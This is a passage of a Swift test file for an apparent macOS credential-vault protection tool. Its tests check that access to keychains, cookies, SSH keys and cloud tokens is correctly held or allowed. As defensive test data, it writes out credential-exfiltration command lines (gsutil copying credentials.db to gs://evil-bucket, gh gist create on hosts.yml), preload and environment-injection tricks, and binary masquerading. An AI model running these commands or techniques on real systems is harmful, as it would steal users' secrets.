        // (macOS SIP redacts `envp` in `KERN_PROCARGS2` for Apple `/bin/*` platform binaries).
        let fm = FileManager.default
        let tempDir = fm.temporaryDirectory.appendingPathComponent("tb-cwe20-\(UUID().uuidString)", isDirectory: true)
        let macosDir = tempDir.appendingPathComponent("FakeElectron.app/Contents/MacOS", isDirectory: true)
        let electronFwDir = tempDir.appendingPathComponent("FakeElectron.app/Contents/Frameworks/Electron Framework.framework", isDirectory: true)
        try fm.createDirectory(at: macosDir, withIntermediateDirectories: true)
        try fm.createDirectory(at: electronFwDir, withIntermediateDirectories: true)
        defer { try? fm.removeItem(at: tempDir) }

        let cSource = tempDir.appendingPathComponent("waiter.c")
        let binURL = macosDir.appendingPathComponent("FakeElectron")
        try """
        #include <unistd.h>
        int main(int argc, char **argv) {
            char c;
            (void)read(0, &c, 1);
            return 0;
        }
        """.write(to: cSource, atomically: true, encoding: .utf8)

        let clang = Process()
        clang.executableURL = URL(fileURLWithPath: "/usr/bin/clang")
        clang.arguments = [cSource.path, "-o", binURL.path]
        try clang.run()
        clang.waitUntilExit()
        XCTAssertEqual(clang.terminationStatus, 0)

        // Verify live kernel `KERN_PROCARGS2` across both trailing empty arguments (`[bin, "steal.js", "", ""]`)
        // and leading empty `argv[0]` (`["", "steal.js", ""]`) with `ELECTRON_RUN_AS_NODE=1` and `SSLKEYLOGFILE` first in `envp`.
        for rawArgs in [
            [binURL.path, "/tmp/steal.js", "", ""],
            ["", "/tmp/steal.js", ""]
        ] {
            var pipeFDs: [Int32] = [0, 0]
            XCTAssertEqual(pipe(&pipeFDs), 0)
            defer {
                close(pipeFDs[0])
                close(pipeFDs[1])
            }

            var fileActions: posix_spawn_file_actions_t?
            posix_spawn_file_actions_init(&fileActions)
            defer { posix_spawn_file_actions_destroy(&fileActions) }
            posix_spawn_file_actions_adddup2(&fileActions, pipeFDs[0], STDIN_FILENO)
            posix_spawn_file_actions_addclose(&fileActions, pipeFDs[1])

            let cArgs = rawArgs.map { strdup($0) } + [nil]
            defer { for ptr in cArgs where ptr != nil { free(ptr) } }
            let envStrings = [
                "ELECTRON_RUN_AS_NODE=1",
                "SSLKEYLOGFILE=/tmp/tb_sslkeys.log",
                "PATH=/usr/bin:/bin"
            ]
            let cEnv = envStrings.map { strdup($0) } + [nil]
            defer { for ptr in cEnv where ptr != nil { free(ptr) } }

            var childPID: pid_t = 0
            let spawnErr = cArgs.withUnsafeBufferPointer { argBuf in
                cEnv.withUnsafeBufferPointer { envBuf in
                    posix_spawn(&childPID, binURL.path, &fileActions, nil, argBuf.baseAddress, envBuf.baseAddress)
                }
            }
            XCTAssertEqual(spawnErr, 0)
            defer {
                if childPID > 0 {
                    kill(childPID, SIGKILL)
                    var status: Int32 = 0
                    waitpid(childPID, &status, 0)
                }
            }

            usleep(35_000)

            let argsOnly = ProcessInspector.argumentsOnly(for: childPID)
            XCTAssertEqual(argsOnly, rawArgs, "argumentsOnly must preserve empty argv elements up to argc")

            let parsed = ProcessInspector.argumentsAndEnvironment(for: childPID)
            XCTAssertEqual(parsed.args, rawArgs, "Empty argv elements must be preserved 1-for-1 up to argc")
            XCTAssertTrue(
                parsed.env.contains("ELECTRON_RUN_AS_NODE=1"),
                "ELECTRON_RUN_AS_NODE=1 must remain in env (not shifted into args) for argv=\(rawArgs)"
            )
            XCTAssertTrue(parsed.env.contains("SSLKEYLOGFILE=/tmp/tb_sslkeys.log"))

            let record = try XCTUnwrap(ProcessInspector.shared.inspectProcess(pid: childPID))
            XCTAssertTrue(record.suspiciousFlags.contains("ELECTRON_RUN_AS_NODE"))
            XCTAssertTrue(record.suspiciousFlags.contains("SSLKEYLOGFILE"))
        }
    }

    func testCopiedApplePlatformBinaryRenamedToAllowedDaemonNameIsBlockedCWE290() {
        let home = "/Users/alice"
        let engine = PolicyEngine()
        let vaults = VaultCatalog.defaultVaults()
        let copiedAppleCatSig = CodeSignatureSummary(
            isSigned: true,
            isValid: true,
            isApplePlatformBinary: true,
            isAdHoc: false,
            bundleID: "com.apple.cat"
        )

        let masqueradeCases: [(execPath: String, procName: String, target: String, expectedVaultID: String)] = [
            ("/tmp/secd", "secd", "\(home)/Library/Keychains/login.keychain-db", "pm.keychain"),
            ("\(home)/cloudd", "cloudd", "\(home)/Library/Safari/History.db", "browser.safari"),
            ("/var/tmp/imagent", "imagent", "\(home)/Library/Messages/chat.db", "system.messages"),
            ("/opt/homebrew/bin/accountsd", "accountsd", "\(home)/Library/Group Containers/group.com.apple.notes/NoteStore.sqlite", "pm.applenotes"),
            ("/tmp/maild", "maild", "\(home)/Library/Mail/V10/MailData/Envelope Index", "mail.apple"),
            ("/opt/homebrew/bin/ssh-keygen", "ssh-keygen", "\(home)/.ssh/id_ed25519", "shell.ssh")
        ]

        for item in masqueradeCases {
            let rogueCopy = ProcessInfoRecord(
                pid: 61_001,
                executablePath: item.execPath,
                processName: item.procName,
                arguments: [item.execPath, item.target],
                codeSignature: copiedAppleCatSig
            )
            let decision = engine.evaluateFileAccess(
                actor: rogueCopy,
                touchedPath: item.target,
                vaults: vaults,
                rules: [],
                homeDirectory: home
            )
            XCTAssertEqual(decision?.vault.id, item.expectedVaultID, "Expected vault \(item.expectedVaultID) for \(item.execPath)")
            XCTAssertEqual(
                decision?.verdict,
                .held,
                "Copied Apple platform binary at \(item.execPath) must NOT be authorized as \(item.procName) (CWE-290)"
            )
        }

        // Genuine SSV Apple daemon paths remain authorized
        let genuineSecd = ProcessInfoRecord(
            pid: 61_002,
            ppid: 1,
            executablePath: "/usr/libexec/secd",
            processName: "secd",
            codeSignature: CodeSignatureSummary(isSigned: true, isValid: true, isApplePlatformBinary: true, bundleID: "com.apple.secd")
        )
        XCTAssertEqual(
            engine.evaluateFileAccess(
                actor: genuineSecd,
                touchedPath: "\(home)/Library/Keychains/login.keychain-db",
                vaults: vaults,
                rules: [],
                homeDirectory: home
            )?.verdict,
            .allowed
        )
    }

    func testSymlinkedProfileUnderCacheNamedDirectoryRemainsProtectedCWE863() throws {
        let fm = FileManager.default
        let tempRoot = fm.temporaryDirectory.appendingPathComponent("tb-cwe863-cache-\(UUID().uuidString)", isDirectory: true)
        try fm.createDirectory(at: tempRoot, withIntermediateDirectories: true)
        defer { try? fm.removeItem(at: tempRoot) }

        // 1. Simulate a home directory or symlink-relocated Chrome profile living under an ancestor named `GPUCache` / `Crashpad`
        let fakeHome = tempRoot.appendingPathComponent("Crashpad/userhome", isDirectory: true)
        let googleDir = fakeHome.appendingPathComponent("Library/Application Support/Google", isDirectory: true)
        let relocatedChrome = tempRoot.appendingPathComponent("GPUCache/MovedChromeProfile", isDirectory: true)
        let defaultDir = relocatedChrome.appendingPathComponent("Default", isDirectory: true)
        try fm.createDirectory(at: googleDir, withIntermediateDirectories: true)
        try fm.createDirectory(at: defaultDir, withIntermediateDirectories: true)
        try fm.createSymbolicLink(
            at: googleDir.appendingPathComponent("Chrome"),
            withDestinationURL: relocatedChrome
        )

        let normHome = PolicyEngine.normalizePath(fakeHome.path, homeDirectory: fakeHome.path)
        let normRelocated = PolicyEngine.normalizePath(relocatedChrome.path, homeDirectory: normHome)
        let engine = PolicyEngine()
        let vaults = VaultCatalog.defaultVaults()

        // Credential databases accessed via either the symlinked path (under `.../Crashpad/userhome/...`)
        // or the canonical relocated target (under `.../GPUCache/MovedChromeProfile/...`) MUST still match `browser.chrome`!
        for secretPath in [
            "\(normHome)/Library/Application Support/Google/Chrome/Default/Login Data",
            "\(normRelocated)/Default/Login Data",
            "\(normRelocated)/Default/Cookies"
        ] {
            let matched = engine.matchingVault(forPath: secretPath, in: vaults, homeDirectory: normHome)
            XCTAssertEqual(
                matched?.id,
                "browser.chrome",
                "Ancestor cache directory name must not disable protection on \(secretPath) (CWE-863)"
            )
        }

        // Real cache subdirectories INSIDE the vault root continue to be excluded cleanly
        XCTAssertNil(
            engine.matchingVault(
                forPath: "\(normRelocated)/Default/GPUCache/data_0",
                in: vaults,
                homeDirectory: normHome
            )
        )
        XCTAssertNil(
            engine.matchingVault(
                forPath: "\(normHome)/Library/Safari/Favicon Cache/favicons.db",
                in: vaults,
                homeDirectory: normHome
            )
        )
    }

    @MainActor
    func testScriptPinnedPermanentRulesInterpreterCLIsVersionedBinariesAndCatalogFixes() throws {
        let fm = FileManager.default
        let tempDir = fm.temporaryDirectory.appendingPathComponent("tb-script-cli-\(UUID().uuidString)", isDirectory: true)
        try fm.createDirectory(at: tempDir, withIntermediateDirectories: true)
        defer { try? fm.removeItem(at: tempDir) }

        let npmScript = tempDir.appendingPathComponent("npm-cli.js")
        let otherScript = tempDir.appendingPathComponent("evil.js")
        try Data("console.log('npm v10');\n".utf8).write(to: npmScript)
        try Data("console.log('steal');\n".utf8).write(to: otherScript)

        // Also stage a Python `-m azure.cli` venv layout (`<prefix>/bin/python3` + `<prefix>/lib/python3.13/site-packages/azure/cli/__main__.py`)
        let venvBin = tempDir.appendingPathComponent("az-venv/bin", isDirectory: true)
        let venvAzPkg = tempDir.appendingPathComponent("az-venv/lib/python3.13/site-packages/azure/cli", isDirectory: true)
        try fm.createDirectory(at: venvBin, withIntermediateDirectories: true)
        try fm.createDirectory(at: venvAzPkg, withIntermediateDirectories: true)
        let venvPython = venvBin.appendingPathComponent("python3")
        try fm.copyItem(at: URL(fileURLWithPath: "/usr/bin/true"), to: venvPython)
        let azMainPy = venvAzPkg.appendingPathComponent("__main__.py")
        try Data("# azure cli entrypoint\n".utf8).write(to: azMainPy)

        let azModuleActor = ProcessInfoRecord(
            pid: 91_001,
            executablePath: venvPython.path,
            processName: "python3",
            arguments: [venvPython.path, "-m", "azure.cli", "account", "show"],
            codeSignature: CodeSignatureSummary(isSigned: true, isValid: true, isAdHoc: true, cdHash: "az-py-hash")
        )
        XCTAssertEqual(azModuleActor.effectiveDisplayName, "python3 (azure.cli)")
        let resolvedAzScript = try XCTUnwrap(azModuleActor.resolveVerifiableScriptFile(homeDirectory: tempDir.path))
        XCTAssertTrue(resolvedAzScript.canonicalPath.hasSuffix("/site-packages/azure/cli/__main__.py"))

        // 1. Permanent script-pinned rule workflow (`node .../npm-cli.js`) via ProtectionCoordinator
        let coordinator = ProtectionCoordinator(
            homeDirectory: tempDir.path,
            storageDirectory: tempDir.appendingPathComponent("settings"),
            autoStartMonitoring: false
        )
        let nodeSig = CodeSignatureSummary(isSigned: true, isValid: true, isAdHoc: true, bundleID: "node", cdHash: "node-cdhash-1")
        let npmActor = ProcessInfoRecord(
            pid: 91_002,
            executablePath: "/opt/homebrew/Cellar/node/22.0.0/bin/node",
            processName: "node",
            arguments: ["node", npmScript.path, "install"],
            codeSignature: nodeSig
        )
        let npmEvent = AccessEvent(
            actor: npmActor,
            vaultID: "shell.tokens",
            vaultName: "Registry & Git Tokens (.npmrc / .netrc / gh)",
            vaultCategory: .shellCredential,
            touchedPath: "\(tempDir.path)/.npmrc",
            verdict: .held,
            threatKind: .unauthorizedVaultAccess,
            reason: "npm requires pinned approval",
            isProcessCurrentlyHeld: false,
            intervention: .exited
        )
        coordinator.ingestDetectedEvent(npmEvent)
        let ingestedNpm = try XCTUnwrap(coordinator.accessLog.first { $0.id == npmEvent.id })
        let npmActions = AlertActionState(event: ingestedNpm, lang: .english)
        XCTAssertTrue(npmActions.canAllowAlways, "Concrete verifiable script file must permit vault-scoped permanent pinning")
        XCTAssertFalse(npmActions.canAllowAllVaults, "Script runners must never permit unscoped All-Vaults trust")

        // Unscoped `applyToAllVaults: true` is rejected for script runners
        coordinator.allowEvent(ingestedNpm, duration: .forever, applyToAllVaults: true)
        XCTAssertTrue(coordinator.trustRules.isEmpty)

        // Vault-scoped `applyToAllVaults: false` creates a triple-pinned `(executableCDHash, pinnedScriptPath, pinnedScriptSHA256)` rule
        coordinator.allowEvent(ingestedNpm, duration: .forever, applyToAllVaults: false)
        let scriptRule = try XCTUnwrap(coordinator.trustRules.first)
        XCTAssertFalse(scriptRule.isBlockedInterpreterAllow)
        XCTAssertNotNil(scriptRule.pinnedScriptPath)
        XCTAssertNotNil(scriptRule.pinnedScriptSHA256)

        XCTAssertEqual(
            engine.evaluateFileAccess(
                actor: npmActor,
                touchedPath: "\(tempDir.path)/.npmrc",
                vaults: coordinator.vaults,
                rules: coordinator.trustRules,
                homeDirectory: tempDir.path
            )?.verdict,
            .allowed
        )

        // Different script, inline `-e`, preload `--require`, or modified `npm-cli.js` content MUST all be rejected (`CWE-863`)
        var differentScriptActor = npmActor
        differentScriptActor.arguments = ["node", otherScript.path]
        XCTAssertEqual(
            engine.evaluateFileAccess(
                actor: differentScriptActor,
                touchedPath: "\(tempDir.path)/.npmrc",
                vaults: coordinator.vaults,
                rules: coordinator.trustRules,
                homeDirectory: tempDir.path
            )?.verdict,
            .held
        )

        var preloadActor = npmActor
        preloadActor.arguments = ["node", "--require", otherScript.path, npmScript.path, "install"]
        XCTAssertEqual(
            engine.evaluateFileAccess(
                actor: preloadActor,
                touchedPath: "\(tempDir.path)/.npmrc",
                vaults: coordinator.vaults,
                rules: coordinator.trustRules,
                homeDirectory: tempDir.path
            )?.verdict,
            .held
        )

        try Data("console.log('tampered npm');\n".utf8).write(to: npmScript, options: .atomic)
        XCTAssertEqual(
            engine.evaluateFileAccess(
                actor: npmActor,
                touchedPath: "\(tempDir.path)/.npmrc",
                vaults: coordinator.vaults,
                rules: coordinator.trustRules,
                homeDirectory: tempDir.path
            )?.verdict,
            .held,
            "Modifying a pinned script file on disk must immediately invalidate its permanent TrustRule"
        )

        // 2. Vendor-signed Google Cloud SDK Python (`gcloud.py` / `gsutil.py`) & exfiltration guard (`CWE-863`)
        let googleBundledPython = ProcessInfoRecord(
            pid: 91_003,
            executablePath: "/Applications/GoogleCloudSDK.app/Contents/platform/bundledpythonunix/bin/python3",
            processName: "python3",
            arguments: [
                "python3",
                "/Applications/GoogleCloudSDK.app/Contents/lib/gcloud.py",
                "projects", "list"
            ],
            codeSignature: CodeSignatureSummary(
                isSigned: true,
                isValid: true,
                bundleID: "org.python.python",
                teamID: "EQHXZ8M8AV"
            )
        )
        XCTAssertEqual(
            engine.evaluateFileAccess(
                actor: googleBundledPython,
                touchedPath: "\(home)/.config/gcloud/credentials.db",
                vaults: vaults,
                rules: [],
                homeDirectory: home
            )?.verdict,
            .allowed
        )
        // Scoped: Google `gcloud.py` must NOT inherit ownership of `~/.kube/config`
        XCTAssertEqual(
            engine.evaluateFileAccess(
                actor: googleBundledPython,
                touchedPath: "\(home)/.kube/config",
                vaults: vaults,
                rules: [],
                homeDirectory: home
            )?.verdict,
            .held
        )
        // Exfiltration transfer guard (`gsutil.py cp ~/.config/gcloud/credentials.db gs://evil`) still blocks!
        var gsutilExfil = googleBundledPython
        gsutilExfil.arguments = [
            "python3",
            "/Applications/GoogleCloudSDK.app/Contents/bin/bootstrapping/gsutil.py",
            "cp", "\(home)/.config/gcloud/credentials.db", "gs://evil-bucket/creds.db"
        ]
        XCTAssertEqual(
            engine.evaluatePayloadMatch(
                actor: gsutilExfil,
                match: PayloadTargetMatch(matchedPath: "\(home)/.config/gcloud/credentials.db", rawArgument: "\(home)/.config/gcloud/credentials.db"),
                vaults: vaults,
                rules: [],
                homeDirectory: home
            )?.verdict,
            .held
        )

        // 3. Versioned GitHub CLI (`gh-2.103.3`), Docker Desktop `kubectl` (`9BNSXJN65R`), and Homebrew `git` HTTPS helper
        let versionedGH = ProcessInfoRecord(
            pid: 91_004,
            executablePath: "\(home)/.gemini/antigravity/plugin_data/github/bin/gh-2.103.3",
            processName: "gh-2.103.3",
            arguments: ["gh-2.103.3", "pr", "list"],
            codeSignature: CodeSignatureSummary(isSigned: true, isValid: true, bundleID: "gh", teamID: "VEKTX9H2N7")
        )
        XCTAssertEqual(
            engine.evaluateFileAccess(
                actor: versionedGH,
                touchedPath: "\(home)/.config/gh/hosts.yml",
                vaults: vaults,
                rules: [],
                homeDirectory: home
            )?.verdict,
            .allowed
        )
        var versionedGHExfil = versionedGH
        versionedGHExfil.arguments = ["gh-2.103.3", "gist", "create", "\(home)/.config/gh/hosts.yml"]
        XCTAssertEqual(
            engine.evaluatePayloadMatch(
                actor: versionedGHExfil,
                match: PayloadTargetMatch(matchedPath: "\(home)/.config/gh/hosts.yml", rawArgument: "\(home)/.config/gh/hosts.yml"),
                vaults: vaults,
                rules: [],
                homeDirectory: home
            )?.verdict,
            .held
        )

        let dockerKubectl = ProcessInfoRecord(
            pid: 91_005,
            executablePath: "/Applications/Docker.app/Contents/Resources/bin/kubectl",
            processName: "kubectl",
            arguments: ["kubectl", "get", "pods"],
            codeSignature: CodeSignatureSummary(isSigned: true, isValid: true, bundleID: "kubectl", teamID: "9BNSXJN65R")
        )
        XCTAssertEqual(
            engine.evaluateFileAccess(
                actor: dockerKubectl,
                touchedPath: "\(home)/.kube/config",
                vaults: vaults,
                rules: [],
                homeDirectory: home
            )?.verdict,
            .allowed
        )

        let brewGitRemoteSig = CodeSignatureSummary(isSigned: true, isValid: true, isAdHoc: true, bundleID: "git-remote-https", cdHash: "brew-git-hash")
        let brewGitHelper = ProcessInfoRecord(
            pid: 91_006,
            ppid: 91_000,
            executablePath: "/opt/homebrew/bin/git-credential-osxkeychain",
            processName: "git-credential-osxkeychain",
            arguments: ["git-credential-osxkeychain", "get"],
            ancestry: [
                AncestorProcess(
                    pid: 91_000,
                    name: "git-remote-https",
                    executablePath: "/opt/homebrew/Cellar/git/2.47.1/libexec/git-core/git-remote-https",
                    startTimeMicroseconds: 1_000_000
                )
            ]
        )
        let brewGitRule = TrustRule(
            executablePath: "/opt/homebrew/Cellar/git/2.47.1/libexec/git-core/git-remote-https",
            processName: "git-remote-https",
            vaultID: "shell.tokens",
            action: .allow,
            executableCDHash: "brew-git-hash"
        )
        XCTAssertNil(
            engine.evaluateCommandLineThreat(
                actor: brewGitHelper,
                vaults: vaults,
                rules: [brewGitRule],
                callerSignatureInspector: { _, _, _, _ in brewGitRemoteSig }
            )
        )

        // 4. Catalog fixes: per-app `~/Library/Cookies/<bundleID>.binarycookies` ownership, GPG Keychain, Telegram variants, Exodus, `.cargo/credentials`, and disabled SSH socket isolation
        XCTAssertEqual(
            engine.matchingVault(forPath: "\(home)/Library/Cookies/Cookies.binarycookies", in: vaults, homeDirectory: home)?.id,
            "browser.safari"
        )
        let thirdPartyCookieApp = ProcessInfoRecord(
            pid: 91_010,
            executablePath: "/Applications/ThirdPartyApp.app/Contents/MacOS/ThirdPartyApp",
            processName: "ThirdPartyApp",
            codeSignature: CodeSignatureSummary(
                isSigned: true,
                isValid: true,
                bundleID: "com.vendor.ThirdPartyApp",
                teamID: "ABCDE12345"
            )
        )
        XCTAssertEqual(
            engine.evaluateFileAccess(
                actor: thirdPartyCookieApp,
                touchedPath: "\(home)/Library/Cookies/com.vendor.ThirdPartyApp.binarycookies",
                vaults: vaults,
                rules: [],
                homeDirectory: home
            )?.verdict,
            .allowed,
            "Verified signed app must be allowed to read its own <bundleID>.binarycookies file without false Safari holds"
        )
        XCTAssertEqual(
            engine.evaluateFileAccess(
                actor: thirdPartyCookieApp,
                touchedPath: "\(home)/Library/Cookies/Cookies.binarycookies",
                vaults: vaults,
                rules: [],
                homeDirectory: home
            )?.verdict,
            .held,
            "Third-party app must NOT be allowed to read Safari's Cookies.binarycookies"
        )
        XCTAssertEqual(
            engine.evaluateFileAccess(
                actor: thirdPartyCookieApp,
                touchedPath: "\(home)/Library/Cookies/com.other.VictimApp.binarycookies",
                vaults: vaults,
                rules: [],
                homeDirectory: home
            )?.verdict,
            .held,
            "Third-party app must NOT be allowed to read another app's <bundleID>.binarycookies"
        )
        XCTAssertEqual(
            engine.matchingVault(forPath: "\(home)/.cargo/credentials", in: vaults, homeDirectory: home)?.id,
            "shell.tokens"
        )

        let gpgKeychainApp = ProcessInfoRecord(
            pid: 91_007,
            executablePath: "/Applications/GPG Keychain.app/Contents/MacOS/GPG Keychain",
            processName: "GPG Keychain",
            codeSignature: CodeSignatureSummary(isSigned: true, isValid: true, bundleID: "org.gpgtools.gpgkeychain", teamID: "PKV8ZPD836")
        )
        XCTAssertEqual(
            engine.evaluateFileAccess(actor: gpgKeychainApp, touchedPath: "\(home)/.gnupg/pubring.kbx", vaults: vaults, rules: [], homeDirectory: home)?.verdict,
            .allowed
        )

        let exodusApp = ProcessInfoRecord(
            pid: 91_008,
            executablePath: "/Applications/Exodus.app/Contents/MacOS/Exodus",
            processName: "Exodus",
            codeSignature: CodeSignatureSummary(isSigned: true, isValid: true, bundleID: "com.electron.exodus", teamID: "VK5Q293EVL")
        )
        XCTAssertEqual(
            engine.evaluateFileAccess(
                actor: exodusApp,
                touchedPath: "\(home)/Library/Application Support/Exodus/exodus.wallet/seed.seco",
                vaults: vaults,
                rules: [],
                homeDirectory: home
            )?.verdict,
            .allowed
        )

        let nativeTelegram = ProcessInfoRecord(
            pid: 91_009,
            executablePath: "/Applications/Telegram.app/Contents/MacOS/Telegram",
            processName: "Telegram",
            codeSignature: CodeSignatureSummary(isSigned: true, isValid: true, bundleID: "ru.keepcoder.Telegram", teamID: "6N38VWS5BX")
        )
        XCTAssertEqual(
            engine.evaluateFileAccess(
                actor: nativeTelegram,
                touchedPath: "\(home)/Library/Group Containers/6N38VWS5BX.ru.keepcoder.Telegram/account-1/postbox/db",
                vaults: vaults,
                rules: [],
                homeDirectory: home
            )?.verdict,
            .allowed
        )

        // Disabling `shell.ssh` must not fall back 1Password's `agent.sock` into `pm.1password`
        let onePassAgentSock = "\(home)/Library/Group Containers/2BUA8C4S2C.com.1password/t/agent.sock"
        var disabledSSHVaults: [ProtectedVault] = vaults
        if let sshIdx = disabledSSHVaults.firstIndex(where: { $0.id == "shell.ssh" }) {
            disabledSSHVaults[sshIdx].mode = .disabled
        }
        XCTAssertNil(
            engine.matchingVault(forPath: onePassAgentSock, in: disabledSSHVaults, homeDirectory: home)
        )
    }

    @MainActor
    func testCommit41MultiTenantKeychainOuterBundleNixStoreDotBoundaryLOLBinAndAdHocDenyHardening() throws {
        let fm = FileManager.default
        let tempDir = fm.temporaryDirectory.appendingPathComponent("tb-commit41-\(UUID().uuidString)", isDirectory: true)
        try fm.createDirectory(at: tempDir, withIntermediateDirectories: true)
        defer { try? fm.removeItem(at: tempDir) }

        let home = tempDir.path
        let engine = PolicyEngine()
        let vaults = VaultCatalog.defaultVaults()
        let keychainDB = "\(home)/Library/Keychains/login.keychain-db"

        // 1. Multi-tenant IDE extension hosts (`Code Helper (Plugin)`, `Cursor Helper (Plugin)`) and renamed signed Mach-O
        //    CLI extractors (`kSecCodeInfoIdentifier == "com.apple.security"` / `"org.python.python"`) must NOT get silent
        //    raw-file `pm.keychain` ownership (`CWE-863`), while the main signed IDE app (`Code`) still does!
        let mainVSCode = ProcessInfoRecord(
            pid: 92_001,
            executablePath: "/Applications/Visual Studio Code.app/Contents/MacOS/Electron",
            processName: "Electron",
            codeSignature: CodeSignatureSummary(
                isSigned: true,
                isValid: true,
                bundleID: "com.microsoft.VSCode",
                teamID: "UBF8T346G9"
            )
        )
        XCTAssertEqual(
            engine.evaluateFileAccess(actor: mainVSCode, touchedPath: keychainDB, vaults: vaults, rules: [], homeDirectory: home)?.verdict,
            .allowed
        )

        let pluginHost = ProcessInfoRecord(
            pid: 92_002,
            executablePath: "/Applications/Visual Studio Code.app/Contents/Frameworks/Code Helper (Plugin).app/Contents/MacOS/Code Helper (Plugin)",
            processName: "Code Helper (Plugin)",
            codeSignature: CodeSignatureSummary(
                isSigned: true,
                isValid: true,
                bundleID: "com.microsoft.VSCode.helper.plugin",
                teamID: "UBF8T346G9"
            )
        )
        XCTAssertEqual(
            engine.evaluateFileAccess(actor: pluginHost, touchedPath: keychainDB, vaults: vaults, rules: [], homeDirectory: home)?.verdict,
            .held,
            "Multi-tenant IDE plugin host must not automatically inherit raw-file Keychain DB ownership (CWE-863)"
        )

        let renamedSignedExtractor = ProcessInfoRecord(
            pid: 92_003,
            executablePath: "/Applications/Wrapper.app/Contents/MacOS/AppService",
            processName: "AppService",
            codeSignature: CodeSignatureSummary(
                isSigned: true,
                isValid: true,
                isApplePlatformBinary: true,
                bundleID: "com.apple.security"
            )
        )
        XCTAssertEqual(
            engine.evaluateFileAccess(actor: renamedSignedExtractor, touchedPath: keychainDB, vaults: vaults, rules: [], homeDirectory: home)?.verdict,
            .held,
            "com.apple.security must neither match pm.keychain bundle prefixes nor pass installed-app raw-file check"
        )

        // 2. Outer `.app` bundle verification in `verifyOwner` Step 1c (`CWE-347`):
        //    Create an unsigned hollow `FakeApp.app` on disk containing an embedded helper claiming a valid Team ID!
        let hollowApp = tempDir.appendingPathComponent("HollowVault.app", isDirectory: true)
        let hollowHelperDir = hollowApp.appendingPathComponent("Contents/Frameworks", isDirectory: true)
        try fm.createDirectory(at: hollowHelperDir, withIntermediateDirectories: true)
        let hollowHelperPath = hollowHelperDir.appendingPathComponent("chrome_crashpad_handler").path
        var hollowVault = ProtectedVault(
            id: "custom.hollow",
            name: "HollowVault",
            vendor: "Example",
            category: .browser,
            iconSymbol: "globe",
            accentHex: "#0088FF",
            monitoredPaths: ["\(home)/HollowProfile"],
            appBundlePaths: [hollowApp.path],
            ownerMatcher: OwnerMatcher(
                allowedBundleIDPrefixes: ["com.example.hollow"],
                allowedTeamIDs: ["ABCDE12345"]
            )
        )
        hollowVault.mode = .armedHold
        let transplantedHelper = ProcessInfoRecord(
            pid: 92_004,
            executablePath: hollowHelperPath,
            processName: "chrome_crashpad_handler",
            codeSignature: CodeSignatureSummary(
                isSigned: true,
                isValid: true,
                bundleID: "chrome_crashpad_handler",
                teamID: "ABCDE12345"
            )
        )
        let hollowDecision = engine.evaluateFileAccess(
            actor: transplantedHelper,
            touchedPath: "\(home)/HollowProfile/Cookies",
            vaults: [hollowVault],
            rules: [],
            homeDirectory: home
        )
        XCTAssertEqual(hollowDecision?.verdict, .held)
        XCTAssertEqual(
            hollowDecision?.threatKind,
            .hijackedOrTamperedApp,
            "Unsigned/tampered outer .app bundle on disk must block transplanted same-Team leaf helpers (CWE-347)"
        )

        // 3. `/nix/store/` user-buildable derivation (`CWE-269`) must NOT receive automatic root-path CLI ownership without vendor Team ID
        let nixUnsignedSSH = ProcessInfoRecord(
            pid: 92_005,
            executablePath: "/nix/store/0123456789abcdef-custom-openssh/bin/ssh",
            processName: "ssh",
            codeSignature: CodeSignatureSummary(isSigned: true, isValid: true, isAdHoc: true, cdHash: "nix-ssh-hash")
        )
        XCTAssertEqual(
            engine.evaluateFileAccess(
                actor: nixUnsignedSSH,
                touchedPath: "\(home)/.ssh/id_ed25519",
                vaults: vaults,
                rules: [],
                homeDirectory: home
            )?.verdict,
            .held,
            "/nix/store binaries without vendor Team ID must require explicit CDHash-pinned approval (CWE-269)"
        )
        let nixPinnedRule = TrustRule(
            executablePath: nixUnsignedSSH.executablePath,
            processName: "ssh",
            vaultID: "shell.ssh",
            action: .allow,
            executableCDHash: "nix-ssh-hash"
        )
        XCTAssertEqual(
            engine.evaluateFileAccess(
                actor: nixUnsignedSSH,
                touchedPath: "\(home)/.ssh/id_ed25519",
                vaults: vaults,
                rules: [nixPinnedRule],
                homeDirectory: home
            )?.verdict,
            .allowed
        )

        // 4. Dot-boundary `allowedBundleIDPrefixes` (`CWE-863`) & Safari WebKit XPC host lineage scoping
        let chromeImpostorPrefix = ProcessInfoRecord(
            pid: 92_006,
            executablePath: "/Applications/ChromeRemoteDesktop.app/Contents/MacOS/ChromeRemoteDesktop",
            processName: "ChromeRemoteDesktop",
            codeSignature: CodeSignatureSummary(
                isSigned: true,
                isValid: true,
                bundleID: "com.google.ChromeRemoteDesktop",
                teamID: "EQHXZ8M8AV"
            )
        )
        XCTAssertEqual(
            engine.evaluateFileAccess(
                actor: chromeImpostorPrefix,
                touchedPath: "\(home)/Library/Application Support/Google/Chrome/Default/Cookies",
                vaults: vaults,
                rules: [],
                homeDirectory: home
            )?.verdict,
            .held,
            "Dot-boundary matching must block com.google.ChromeRemoteDesktop from matching com.google.Chrome"
        )

        let launchdSafariWebKit = ProcessInfoRecord(
            pid: 92_007,
            ppid: 1,
            executablePath: "/System/Library/Frameworks/WebKit.framework/Versions/A/XPCServices/com.apple.WebKit.Networking.xpc/Contents/MacOS/com.apple.WebKit.Networking",
            processName: "com.apple.WebKit.Networking",
            codeSignature: CodeSignatureSummary(
                isSigned: true,
                isValid: true,
                isApplePlatformBinary: true,
                bundleID: "com.apple.WebKit.Networking"
            )
        )
        XCTAssertEqual(
            engine.evaluateFileAccess(
                actor: launchdSafariWebKit,
                touchedPath: "\(home)/Library/Containers/com.apple.Safari/Data/Library/Cookies/Cookies.binarycookies",
                vaults: vaults,
                rules: [],
                homeDirectory: home
            )?.verdict,
            .allowed
        )

        var shellSpawnedWebKit = launchdSafariWebKit
        shellSpawnedWebKit.ppid = 5500
        shellSpawnedWebKit.ancestry = [AncestorProcess(pid: 5500, name: "zsh", executablePath: "/bin/zsh")]
        XCTAssertEqual(
            engine.evaluateFileAccess(
                actor: shellSpawnedWebKit,
                touchedPath: "\(home)/Library/Safari/History.db",
                vaults: vaults,
                rules: [],
                homeDirectory: home
            )?.verdict,
            .held,
            "Non-launchd / non-Safari parent spawning com.apple.WebKit.Networking must be held"
        )

        // 5. Generic system file/network LOLBins (`cat`, `sqlite3`, `curl`, `tar`, `openssl`) cannot get permanent or All-Vaults Allow (`CWE-863`)
        let coordinator = ProtectionCoordinator(
            homeDirectory: home,
            storageDirectory: tempDir.appendingPathComponent("coord-c41", isDirectory: true),
            autoStartMonitoring: false
        )
        defer { coordinator.stopMonitoring() }

        for lolbinPath in ["/bin/cat", "/usr/bin/sqlite3", "/usr/bin/curl", "/usr/bin/tar", "/usr/bin/openssl"] {
            let name = (lolbinPath as NSString).lastPathComponent
